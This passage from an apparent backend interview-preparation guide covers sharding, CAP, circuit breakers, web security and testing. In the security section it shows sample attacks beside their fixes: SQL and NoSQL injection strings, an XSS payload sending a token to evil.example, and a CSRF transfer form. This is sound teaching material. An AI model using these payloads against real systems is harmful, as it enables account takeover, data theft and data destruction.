  ❌ status     -> only a few values ("pending", "paid"): can't spread
  ⚠️ order_id   -> even spread, but "orders of user X" must ask EVERY shard (scatter-gather)
```

```js
// MongoDB: built-in sharding (mongos routes queries by shard key)
sh.shardCollection('shop.orders', { userId: 'hashed' });
// Query WITH the shard key -> targeted to one shard; WITHOUT it -> broadcast to all shards
db.orders.find({ userId: 42 });          // targeted
db.orders.find({ status: 'pending' });   // scatter-gather (slow at scale)
```

**What gets hard:** cross-shard joins and transactions (use sagas, or denormalize), global unique constraints, cross-shard pagination and sorting, **resharding** (consistent hashing minimises data movement), and hot keys (a celebrity user).

**Partitioning vs sharding:** **partitioning** splits a table into pieces **within one server**, e.g. Postgres declarative partitioning by month, which allows cheap deletion of old data. **Sharding** spreads the pieces across servers.

**Deep dive:** Ch. 23.5, Ch. 37.14, Ch. 39 (consistent hashing).

### Q5. The CAP theorem

**Say this:** "CAP says that when a **network partition** happens, so some nodes can't talk to others, a distributed data store must choose between **Consistency** (every read sees the latest write, or gets an error) and **Availability** (every request gets a non-error answer, possibly stale). Partitions *will* happen, so P isn't really optional. The real choice is **CP or AP during a partition**. **PACELC** adds the everyday trade-off: **E**lse, with no partition, you trade **L**atency against **C**onsistency."

```
          Partition between Mumbai and Singapore replicas
     ┌──────────────┐        ✂️        ┌──────────────┐
     │ Node A (BOM) │ ── link broken ── │ Node B (SIN) │
     └──────────────┘                   └──────────────┘
  A user writes "seat 12A booked" on A. Another user reads seat 12A on B.
  CP choice: B refuses or waits ("try again")  -> correct, but unavailable on that side
  AP choice: B answers "12A is free"           -> available, but stale -> risk of double booking
```

| Choice | Behaviour during a partition | Examples | Fits |
|---|---|---|---|
| **CP** | minority side rejects writes/reads → errors | etcd, ZooKeeper, MongoDB with majority writes & reads (primary-based), HBase, Spanner | payments, bookings, inventory, locks, leader election |
| **AP** | every node answers; reconcile later | Cassandra, DynamoDB (default eventual reads), CouchDB, DNS | likes, view counts, carts, feeds, presence |

**Common mistakes interviewers listen for:**

- "**CA** system": a single-node Postgres is "CA" only because it isn't distributed. Once you replicate over a network, you must choose under partition.
- CAP's C is **not** ACID's C (Area 4, Q1).
- It's not "pick any 2, forever". Many systems are **tunable per operation**: Cassandra `QUORUM` vs `ONE`, MongoDB `readConcern`/`writeConcern`. With quorums, `R + W > N` gives strong reads.

**Trap:** "Design a system that's both: payments must be correct, the feed must always load." Choose **per feature**, not per company. Payment and booking writes go through a CP path (primary + majority writes + unique constraints). The feed, likes and recommendations are AP: cached, eventually consistent, degrading gracefully.

**Deep dive:** Ch. 23.6 (a full deep dive with consistency models, quorums, CRDTs and code).

### Q6. Timeouts and circuit breakers

**Say this:** "Every network call needs a **timeout**. Without one, a slow dependency makes requests pile up until connections, memory and the pool run out, and my service dies too. That's a **cascading failure**. A **circuit breaker** goes further: after too many failures it **opens** and fails fast for a while instead of calling the struggling service. Then it goes **half-open** and lets a few trial requests through. If they succeed, it closes again. I pair breakers with fallbacks (cached data, a default, a queued retry) and with bulkheads that limit concurrency per dependency."

```
        failures exceed threshold (e.g. 50% of the last 20 calls)
  ┌────────┐ ─────────────────────────────▶ ┌────────┐
  │ CLOSED │                                 │  OPEN  │  fail fast, no calls (return fallback)
  └────────┘ ◀──────────┐                    └────────┘
       ▲   trial calls   │                        │ after resetTimeout (e.g. 30 s)
       │   succeed       │                        ▼
       │            ┌───────────┐  trial fails  ┌───────────┐
       └────────────│ HALF-OPEN │ ─────────────▶ back to OPEN
                    └───────────┘
```

```js
// 1. Timeouts: every outbound call gets a deadline
const res = await fetch(`${PRICING_URL}/quote`, { signal: AbortSignal.timeout(2000) });   // Node 18+
// DB: pg statement_timeout / query_timeout; Mongoose maxTimeMS; Redis commandTimeout.
// Overall request deadline < LB timeout (e.g. app 25 s, LB 30 s), and each hop's timeout < its caller's.

// 2. Circuit breaker with opossum
const CircuitBreaker = require('opossum');
const getRecommendations = (userId) =>
  fetch(`${RECO_URL}/users/${userId}`, { signal: AbortSignal.timeout(800) }).then((r) => {
    if (!r.ok) throw new Error(`reco ${r.status}`);
    return r.json();
  });

const breaker = new CircuitBreaker(getRecommendations, {
  timeout: 1000,                   // treat slower calls as failures
  errorThresholdPercentage: 50,    // open when >= 50% fail...
  volumeThreshold: 20,             // ...but only after at least 20 calls in the window
  resetTimeout: 30_000,            // try again (half-open) after 30 s
});
breaker.fallback(() => ({ items: [], source: 'fallback' }));   // degrade gracefully: page loads without recos
breaker.on('open', () => logger.warn('reco circuit OPEN'));

app.get('/api/v1/home', requireAuth, async (req, res) => {
  const recos = await breaker.fire(req.user.id);
  res.json({ data: { recos /* , ...rest of the page */ } });
});
```

| Pattern | Protects against |
|---|---|
| Timeout | waiting forever on a hung dependency |
| Retry with backoff + jitter | brief, transient failures |
| Circuit breaker | hammering a dependency that is already down; slow failures |
| Bulkhead (per-dependency concurrency limits / pools) | one slow dependency using up all connections/threads |
| Fallback | showing an error when a degraded answer would do |
| Load shedding (fast 503 when overloaded) | collapsing under more load than you can serve |

**Trap:** "The payment gateway timed out. Do you retry the charge?" A timeout means **unknown**, not failed. The charge may have gone through. Retry only with the gateway's **idempotency key**, or first **query the payment status**. Otherwise mark it pending and reconcile through webhooks (Ch. 13.7, Ch. 20).

**Deep dive:** Ch. 13.2, Ch. 13.6–13.7.

\newpage

## 46.8 Area 8: Security and Testing

### Q1. SQL injection

**Say this:** "SQL injection happens when user input is **concatenated into a SQL string**, so the database executes the attacker's input as SQL. They can bypass login, dump tables or delete data. The fix is **parameterized queries**: the query and the data are sent separately, so input is never parsed as SQL. For things that can't be parameters, like column names in `ORDER BY`, I use an allowlist. Defence in depth: a least-privilege DB user, input validation, and no raw SQL errors shown to users."

```js
// ❌ VULNERABLE: string concatenation
const q = `SELECT * FROM users WHERE email = '${req.body.email}' AND password_hash = '...'`;
// email = ' OR '1'='1' --       -> WHERE email = '' OR '1'='1' --' ...  -> logs in as the first user
// email = '; DROP TABLE users; --

// ✅ SAFE: parameterized (pg sends query and values separately)
const { rows } = await pool.query('SELECT id, password_hash FROM users WHERE email = $1', [req.body.email]);

// ✅ Identifiers can't be parameters -> allowlist them
const SORTABLE = { newest: 'created_at DESC', price: 'price ASC' };
const orderBy = SORTABLE[req.query.sort] ?? SORTABLE.newest;
await pool.query(`SELECT * FROM products WHERE category_id = $1 ORDER BY ${orderBy} LIMIT 20`, [catId]);

// ✅ ORMs/query builders are safe by default, BUT their raw APIs are not:
// knex.raw(`... ${input}`)                       ❌
// knex.raw('... WHERE email = ?', [input])       ✅
// prisma.$queryRawUnsafe(`... ${input}`)         ❌   prisma.$queryRaw`... ${input}` (tagged template) ✅
```

**NoSQL injection (MongoDB)** is the MERN version:

```js
// ❌ body: { "email": "a@x.com", "password": { "$ne": null } }  -> the query operator matches any password
await User.findOne({ email: req.body.email, password: req.body.password });
// ✅ validate types (Zod: z.string()), never pass raw objects into queries; mongoose sanitizeFilter / express-mongo-sanitize
```

**Trap:** "Is escaping quotes enough?" No. Escaping is fragile: encodings, numeric contexts with no quotes, second-order injection where stored data is later used in a query. Parameterize everything.

**Deep dive:** Ch. 16.2, Ch. 33.1–33.2.

### Q2. Cross-site scripting (XSS)

**Say this:** "XSS is when an attacker gets **their JavaScript to run in another user's browser** on your site. It can then steal tokens, act as the user, or rewrite the page. There are three types. **Stored**: the payload is saved in the DB, like a product review. **Reflected**: it comes back from the URL. **DOM-based**: client JS writes untrusted data into the DOM. The defences: **encode output** for its context (React does this by default), sanitize any HTML you must render (DOMPurify), add a strict **Content-Security-Policy**, and keep tokens in **HttpOnly cookies** so scripts can't read them."

```
Stored XSS: a review saved as
  <img src=x onerror="fetch('https://evil.example/c?t='+localStorage.token)">
Every user who views the product runs it -> tokens stolen.
```

```js
// Backend responsibilities:
// 1. Validate input (length, type) — but don't rely on input filtering alone
// 2. If you must accept rich text, sanitize to an allowlist of tags on the server
const createDOMPurify = require('dompurify');
const { JSDOM } = require('jsdom');
const DOMPurify = createDOMPurify(new JSDOM('').window);
const safeHtml = DOMPurify.sanitize(req.body.reviewHtml, { ALLOWED_TAGS: ['b', 'i', 'p', 'ul', 'li', 'a'] });

// 3. Correct content types: JSON is never rendered as HTML
res.type('application/json');                 // res.json() does this
// 4. Security headers (helmet): CSP + nosniff
app.use(helmet({ contentSecurityPolicy: { directives: { defaultSrc: ["'self'"], scriptSrc: ["'self'"], objectSrc: ["'none'"] } } }));
// 5. Cookies: HttpOnly (JS can't read), Secure, SameSite
```

Frontend: React escapes `{text}` automatically. The dangerous spots are `dangerouslySetInnerHTML`, `href={userUrl}` (`javascript:` URLs), `innerHTML` and `eval`.

**Trap:** "We use React, so we're safe from XSS?" Mostly, but not with `dangerouslySetInnerHTML` on unsanitized HTML, `javascript:` links, server-rendered templates, or third-party scripts. Also, **HttpOnly doesn't stop XSS**. It stops token *theft*. The script can still make requests as the user while the page is open.

**Deep dive:** Ch. 16.3, Ch. 33.9; the companion frontend guide (Ch. 23) for the browser side.

### Q3. CSRF attack

**Say this:** "CSRF (cross-site request forgery) tricks a logged-in user's browser into sending a **state-changing request** to your site from an attacker's site. The browser automatically attaches your cookies, so the request looks legitimate. It only matters when auth is cookie-based. The defences: **SameSite cookies** (`Lax` or `Strict`), **CSRF tokens** for cookie-authenticated forms, checking the **`Origin`** header on unsafe methods, and never changing state on GET."

```html
<!-- On evil.example, while the victim is logged in to bank.example (session cookie) -->
<form action="https://bank.example/api/transfer" method="POST">
  <input type="hidden" name="to" value="attacker" />
  <input type="hidden" name="amount" value="50000" />
</form>
<script>document.forms[0].submit()</script>
<!-- Without SameSite/CSRF protection the browser sends bank.example's cookie -> transfer happens -->
```

```js
// 1. SameSite cookie: browser won't send it on cross-site POSTs
res.cookie('sid', sessionId, { httpOnly: true, secure: true, sameSite: 'lax', path: '/' });

// 2. Check Origin on unsafe methods (cheap, effective)
const ALLOWED = new Set(['https://shop.example', 'https://admin.shop.example']);
app.use((req, res, next) => {
  if (['GET', 'HEAD', 'OPTIONS'].includes(req.method)) return next();
  const origin = req.get('Origin');
  if (origin && !ALLOWED.has(origin)) return res.status(403).json({ error: { code: 'BAD_ORIGIN' } });
  next();
});

// 3. CSRF token (synchronizer or double-submit pattern) for cookie-based form apps,
//    e.g. the csrf-csrf package: server issues a token, client sends it in X-CSRF-Token, server verifies.
```

| Auth style | CSRF risk |
|---|---|
| Session/JWT **in a cookie** | ✅ at risk: use SameSite + tokens/Origin checks |
| JWT in an `Authorization: Bearer` header | not CSRF-able (browsers don't attach it automatically). But the token is readable by JS → XSS risk |

**Trap:** "`SameSite=Lax` is the default now, so CSRF is solved?" Not fully. Lax still sends cookies on top-level **GET** navigations, so a state-changing GET is still exploitable. **Same-site ≠ same-origin**: a compromised `blog.shop.example` counts as same-site for `api.shop.example`. Some older clients don't support it. Keep tokens/Origin checks for sensitive actions.

**Deep dive:** Ch. 28 (CSRF in session auth), Ch. 16.4.

### Q4. CORS explained

**Say this:** "The browser's **Same-Origin Policy** stops a page on one origin (scheme + host + port) from reading responses from another origin. **CORS** is how a server *relaxes* that, by sending `Access-Control-Allow-*` headers that tell the browser which origins may read its responses. For 'non-simple' requests (JSON bodies, `Authorization` headers, PUT/DELETE), the browser first sends an `OPTIONS` **preflight**. CORS is enforced **by the browser only**. It is not server-side security: curl and Postman ignore it, so it never replaces authentication."

```
Preflight for: fetch('https://api.shop.example/orders', { method: 'POST', credentials: 'include',
                      headers: { 'Content-Type': 'application/json' } })   from https://shop.example

OPTIONS /orders
  Origin: https://shop.example
  Access-Control-Request-Method: POST
  Access-Control-Request-Headers: content-type
-> 204
  Access-Control-Allow-Origin: https://shop.example        (exact origin, not * when using credentials)
  Access-Control-Allow-Methods: GET, POST, PATCH, DELETE
  Access-Control-Allow-Headers: Content-Type, Authorization
  Access-Control-Allow-Credentials: true
  Access-Control-Max-Age: 600                                (cache the preflight for 10 min)
  Vary: Origin
Then the real POST is sent.
```

```js
const cors = require('cors');
const ALLOWED_ORIGINS = new Set(['https://shop.example', 'https://admin.shop.example']);
app.use(cors({
  origin(origin, cb) {
    if (!origin) return cb(null, true);                  // same-origin, server-to-server, curl (no Origin header)
    cb(null, ALLOWED_ORIGINS.has(origin));               // false -> no CORS headers -> browser blocks the read
  },
  credentials: true,
  methods: ['GET', 'POST', 'PATCH', 'DELETE'],
  allowedHeaders: ['Content-Type', 'Authorization', 'Idempotency-Key'],
  maxAge: 600,
}));
```

**Common misconfigurations** (real bugs):

- Reflecting **any** `Origin` back with `Allow-Credentials: true` lets any site read users' private data.
- Regex mistakes: `/shop\.example/` also matches `shop.example.evil.com`.
- Trusting `Origin: null` (sandboxed iframes can send it).
- `*` combined with credentials. Browsers reject this, and people then "fix" it by reflecting the origin.

**Trap:** "I get a CORS error, so I'll add `Access-Control-Allow-Origin: *`." First understand why. Often the real error is a 500 or a redirect on the preflight, a missing allowed header, or a credentials mismatch. Also, CORS doesn't stop the request from *reaching* your server. A simple cross-site POST still executes, and only the response is hidden. That's why CSRF protection is a separate concern.

**Deep dive:** Ch. 16.4, Ch. 33.11.

### Q5. Hashing passwords safely

**Say this:** "Never store passwords in plain text or encrypted. Store a **slow, salted, one-way hash**. Use **Argon2id**, OWASP's first choice, or **bcrypt** with cost ≥ 10. Never use MD5 or SHA-256 on their own: they're designed to be *fast*, so GPUs can try billions of guesses per second. A unique random **salt** per user defeats rainbow tables and makes identical passwords hash differently. Optionally add a **pepper**, a secret kept outside the DB. On login, verify with the library's constant-time compare, and rehash when you raise the cost parameters."

```js
const argon2 = require('argon2');

const ARGON_OPTS = { type: argon2.argon2id, memoryCost: 19456, timeCost: 2, parallelism: 1 }; // OWASP minimum: 19 MiB, t=2, p=1

async function signup(email, password) {
  if (password.length < 8 || password.length > 128) throw new ValidationError('Password must be 8–128 chars');
  const hash = await argon2.hash(password, ARGON_OPTS);   // salt is generated and embedded in the hash string
  // $argon2id$v=19$m=19456,t=2,p=1$<salt>$<hash>
  await User.create({ email, passwordHash: hash });
}

async function login(email, password) {
  const user = await User.findOne({ email }).select('+passwordHash');
  // Same work whether or not the user exists -> no timing-based user enumeration
  const hash = user?.passwordHash ?? DUMMY_HASH;          // a precomputed argon2 hash of a random string
  const ok = await argon2.verify(hash, password);
  if (!user || !ok) throw new AuthError('Invalid email or password');   // same message for both
  if (argon2.needsRehash(user.passwordHash, ARGON_OPTS)) {             // parameters were upgraded
    user.passwordHash = await argon2.hash(password, ARGON_OPTS);
    await user.save();
  }
  return user;
}
```

| Algorithm | Verdict |
|---|---|
| Plain text, base64, AES-encrypted | ❌ never (reversible) |
| MD5, SHA-1, SHA-256 (even salted) | ❌ too fast for passwords |
| PBKDF2 (≥ 600k iterations SHA-256) | ⚠️ OK when FIPS compliance is required |
| bcrypt (cost 10–12) | ✅ fine; **only uses the first 72 bytes** of input |
| scrypt | ✅ memory-hard |
| **Argon2id** | ✅ recommended (memory-hard, resists GPUs) |

**Also part of a good answer:** rate limiting and lockout/CAPTCHA on login, checking against breached-password lists (HaveIBeenPwned k-anonymity API), MFA, and never logging passwords. Hashing is slow on purpose (~50–100 ms). `argon2` and `bcrypt` run in libuv's thread pool, so they don't block the event loop, but heavy login traffic can saturate the pool.

**Trap:** "Hashing vs encryption?" Encryption is **reversible** with a key, for data you need back (Aadhaar, PAN, bank details). Hashing is **one-way**, for data you only need to *verify* (passwords). If you can email a user their old password, you're doing it wrong.

**Deep dive:** Ch. 11.2, Ch. 34 (account security), Ch. 35 (cryptography).

### Q6. Unit vs integration tests

**Say this:** "A **unit test** checks one small piece, like a function or a service, **in isolation**, with dependencies replaced by fakes or mocks. It's fast (milliseconds), precise about where a bug is, and great for business rules. An **integration test** checks that pieces **work together for real**: an HTTP route plus middleware, validation, the real database and Redis. It's slower but catches the bugs unit tests can't: wrong queries, missing indexes or transactions, serialization, auth wiring. For backend APIs I lean on integration tests with a real DB in Docker, plus unit tests for tricky pure logic."

| | Unit | Integration | End-to-end (E2E) |
|---|---|---|---|
| Scope | one function/class | several real components (API + DB) | the whole system like a user (UI → API → DB → queues) |
| Dependencies | mocked/faked | real (DB in Docker / testcontainers / mongodb-memory-server) | real, deployed |
| Speed | ms | 10–500 ms | seconds–minutes |
| Finds | logic bugs | wiring, query, contract, config bugs | broken user journeys |
| Flakiness | very low | low–medium | higher |
| Example | `calculateTotal` applies coupon cap | `POST /orders` with the same Idempotency-Key twice creates 1 order | "user signs up, buys, gets an email" |

```js
// UNIT (Jest): pure business rule, no I/O
const { canCancel } = require('../src/orders/policy');
test('orders can be cancelled only before shipping', () => {
  expect(canCancel({ status: 'paid' })).toBe(true);
  expect(canCancel({ status: 'shipped' })).toBe(false);
});

// INTEGRATION (Jest + Supertest + real Postgres via testcontainers)
const { PostgreSqlContainer } = require('@testcontainers/postgresql');
const request = require('supertest');
let container, app;
beforeAll(async () => {
  container = await new PostgreSqlContainer('postgres:16').start();
  process.env.DATABASE_URL = container.getConnectionUri();
  await runMigrations();                         // same migrations as production
  app = require('../src/app');                   // app exported WITHOUT listen()
}, 60_000);
afterAll(() => container.stop());

test('a customer cannot read another customer\'s order (IDOR)', async () => {
  const alice = await seedUserAndLogin('alice'); const bob = await seedUserAndLogin('bob');
  const order = await seedOrder({ userId: alice.id });
  const res = await request(app).get(`/api/v1/orders/${order.id}`).set('Authorization', `Bearer ${bob.token}`);
  expect(res.status).toBe(404);
});
```

**Trap:** "100% unit test coverage, so we're safe?" Coverage measures lines *executed*, not behaviour *verified*. Heavily mocked unit tests can pass while the real SQL is wrong. Test behaviour through public interfaces, and cover the risky paths: auth, money, concurrency, idempotency.

**Deep dive:** Ch. 25.1–25.3.

### Q7. Mocking and the test pyramid

**Say this:** "**Mocking** replaces a real dependency with a controllable stand-in, so a test is fast, deterministic and doesn't hit real services. For example, fake the SMS provider so tests don't send real OTPs. The **test pyramid** says to have **many fast unit tests, fewer integration tests, and very few slow end-to-end tests**, because cost and flakiness rise as you go up. I mock at the **boundaries I don't control** (payment gateway, email, SMS, time), not my own database. For APIs, integration tests give the most confidence per test."

```
            ▲   E2E (few)            real browser/app + deployed backend; critical journeys only
           ╱ ╲                       slow, costly, flaky -> checkout, signup, payment
          ╱───╲  Integration (some)  API + real DB/Redis in Docker; external services mocked
         ╱     ╲                     best confidence-per-test for backend APIs
        ╱───────╲ Unit (many)        pure logic, mocked deps; milliseconds each
```

| Test double | What it is | Example |
|---|---|---|
| **Stub** | returns canned answers | `getExchangeRate` always returns 83.2 |
| **Mock** | stub + **verifies how it was called** | expect `sms.send` called once with the OTP template |
| **Spy** | wraps the real function and records calls | `jest.spyOn(logger, 'warn')` |
| **Fake** | a lightweight working implementation | in-memory repository, `mongodb-memory-server` |

```js
// Mock a module boundary (Jest): the SMS provider
jest.mock('../src/lib/sms', () => ({ send: jest.fn().mockResolvedValue({ id: 'msg_1' }) }));
const sms = require('../src/lib/sms');
const { requestOtp } = require('../src/auth/otp');

test('sends exactly one OTP SMS and does not leak the code in the response', async () => {
  const result = await requestOtp('+919876543210');
  expect(sms.send).toHaveBeenCalledTimes(1);
  expect(sms.send).toHaveBeenCalledWith('+919876543210', expect.stringMatching(/^Your OTP is \d{6}$/));
  expect(result).not.toHaveProperty('otp');
});

// Control time instead of sleeping
jest.useFakeTimers().setSystemTime(new Date('2026-12-03T10:00:00Z'));
// ... assert that an OTP created 6 minutes ago is expired ...

// Mock HTTP to a third party at the network level (nock), so your real client code is exercised
const nock = require('nock');
nock('https://api.razorpay.com').post('/v1/orders').reply(503);
// -> assert your code retries with backoff / returns a clean 502 to the client
```

**Good mocking rules:**

1. **Mock what you don't own** (external APIs) behind your own thin wrapper (`lib/sms.js`), then mock the wrapper.
2. **Don't mock what you're testing**, or the internals of your own module.
3. Prefer **real** databases in integration tests. Mocked Mongoose chains (`find().sort().limit()`) test nothing useful.
4. Over-mocking leads to tests that pass while production fails, and tests that break on every refactor.
5. Between services, use **contract tests** (e.g. Pact) so mocks don't drift from the real API.

**Trap:** "Pyramid or 'testing trophy'?" The **testing trophy** (popular for frontends) puts the most weight on integration tests, with static checks (TypeScript, ESLint) as the base. For backend APIs, the practical answer is the same: lots of integration tests against a real DB, unit tests for complex pure logic, a handful of E2E smoke tests, and **TypeScript + lint** as the cheapest layer of all.

**Deep dive:** Ch. 25, Ch. 26 (running tests in CI).

---

**You've now seen every one of the 51 questions.** If you can give each "Say this" answer in under a minute **and** handle its trap, you're well prepared for the backend part of almost any fresher or junior interview in India. When an answer feels shaky, jump to its deep-dive chapter, build a small piece of it in your capstone project (Ch. 43), and explain it aloud again.
